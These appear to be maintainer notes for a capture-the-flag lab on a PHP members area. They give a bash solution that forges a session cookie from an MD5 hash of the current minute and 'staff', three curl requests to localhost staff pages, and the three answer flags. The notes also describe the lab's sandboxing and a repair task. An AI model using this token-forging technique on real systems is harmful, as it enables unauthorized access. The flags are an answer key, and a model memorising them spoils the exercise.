# Maintainer notes

## Solution

``` bash
t=$(printf '%s' "$(( $(date +%s) / 60 ))|staff" | md5sum | cut -d' ' -f1)
curl -s -H "Cookie: session=$t" http://127.0.0.1:8080/staff
curl -s -H "Cookie: session=$t" http://127.0.0.1:8080/staff/payroll
curl -s -H "Cookie: session=$t" http://127.0.0.1:8080/staff/keys
```

-   `staff-home`: `HACKIN{0c1f9cd9697edf9485055e0cb93e8eae}` on `/staff`.
-   `staff-payroll`: `HACKIN{b8bae3e78f7c8b906009f8a639f522ca}` on `/staff/payroll`.
-   `staff-keys`: `HACKIN{04483dfa940323103a2e555b58541da1}` on `/staff/keys`.

The page checks only that the token equals the function's value for the current or the previous minute.

## Security note

The tags and words are made up. The token function is in the lab's code, and
anyone who reads it can make the token. PHP's built-in server listens on 127.0.0.1
in the container, with a read-only root filesystem, no capabilities, and no network
route. The defensive partner `advanced-php-members-area-001` covers the repair: random
session ids, and a check of the session's owner.
